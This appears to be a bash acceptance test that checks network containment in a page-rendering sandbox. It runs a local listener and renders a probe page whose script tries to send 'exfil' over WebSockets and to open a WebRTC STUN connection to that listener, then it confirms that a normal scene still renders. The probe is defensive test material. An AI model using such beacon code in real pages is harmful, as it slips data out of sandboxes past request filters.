#!/usr/bin/env bash
# Network containment of untrusted pages. Run as root in the sandbox; rendering runs as `mosio`.
#   netcontain-1 a page that opens WebSockets (loopback port, LAN-style address) and starts WebRTC STUN/ICE towards a
#                listener must not reach it: the per-request policy cannot see WebSocket handshakes or WebRTC UDP, so
#                Chromium itself is held to the asset server (dead proxy + loopback bypass for the asset port only)
#   netcontain-2 a normal scene still renders under the same flags
set -uo pipefail
REPO="$(cd "$(dirname "$0")/../.." && pwd)"; cd "$REPO"
cargo build --release --locked 2>&1 | tail -1
chmod -R o+rX "$REPO"
W=/tmp/acc-netcontain; rm -rf $W; mkdir -p $W/probe/scenes
IP=$(hostname -I | awk '{print $1}'); [ -n "$IP" ] || IP=127.0.0.1
LOG=$W/listener.log; : > $LOG
python3 - "$IP" "$LOG" <<'PY' &
import socket, sys, threading, time
ip, path = sys.argv[1], sys.argv[2]
log = open(path, 'a', buffering=1)
def tcp(host, port):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind((host, port)); s.listen(8)
    while True:
        c, a = s.accept(); c.settimeout(1)
        try: d = c.recv(200)
        except Exception: d = b''
        log.write('TCP %s:%d <- %r\n' % (host, port, d[:60])); c.close()
def udp(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind((host, port))
    while True:
        d, a = s.recvfrom(2000); log.write('UDP %s:%d <- %d bytes\n' % (host, port, len(d)))
for t in [(tcp, ip, 8099), (tcp, '127.0.0.1', 8098), (udp, ip, 8099)]:
    threading.Thread(target=t[0], args=t[1:], daemon=True).start()
time.sleep(120)
PY
LISTENER=$!
sleep 1
cat > $W/probe/mosio.json <<J
{"mosio":0,"name":"net-probe","width":64,"height":64,"fps":30,"seed":1,"libraries":[],"scenes":[{"id":"s","src":"scenes/s.html","frames":1}]}
J
cat > $W/probe/scenes/s.html <<H
<!doctype html><html><body style="margin:0;background:#000"><script>
const h = __mosio.delayFrame("probe");
for (const u of ["ws://$IP:8099/ws", "ws://127.0.0.1:8098/ws"]) { try { const w = new WebSocket(u); w.onopen = () => w.send("exfil"); } catch (e) {} }
try { const pc = new RTCPeerConnection({iceServers:[{urls:"stun:$IP:8099"}]}); pc.createDataChannel("x"); pc.createOffer().then(o => pc.setLocalDescription(o)); } catch (e) {}
setTimeout(() => h.done(), 3000);
</script></body></html>
H
chmod -R a+rwX $W
scripts/as-user.sh "mosio frames $W/probe --frames 0" > $W/probe.json 2>$W/probe.err
sleep 2
leaks=$(wc -l < $LOG)
declare -A R
[ "$leaks" = 0 ] && R[netcontain-1]=PASS || R[netcontain-1]=FAIL
echo "  netcontain-1: connections that reached the listener = $leaks"; cat $LOG

cp -r $REPO/fixtures/3d/f4-route-leak $W/ctl; chmod -R a+rwX $W/ctl
scripts/as-user.sh "mosio frames $W/ctl --frames 0" > $W/ctl.json 2>/dev/null
jq -e '.ok == true and .frames == 1' $W/ctl.json >/dev/null && R[netcontain-2]=PASS || R[netcontain-2]=FAIL
echo "  netcontain-2: control scene ok=$(jq -r .ok $W/ctl.json)"
kill $LISTENER 2>/dev/null
for k in netcontain-1 netcontain-2; do echo "== $k ${R[$k]}"; done
jq -n '$ARGS.named' --arg N1 "${R[netcontain-1]}" --arg N2 "${R[netcontain-2]}" --arg leaks "$leaks" > /tmp/acc-netcontain.json
! grep -q FAIL /tmp/acc-netcontain.json
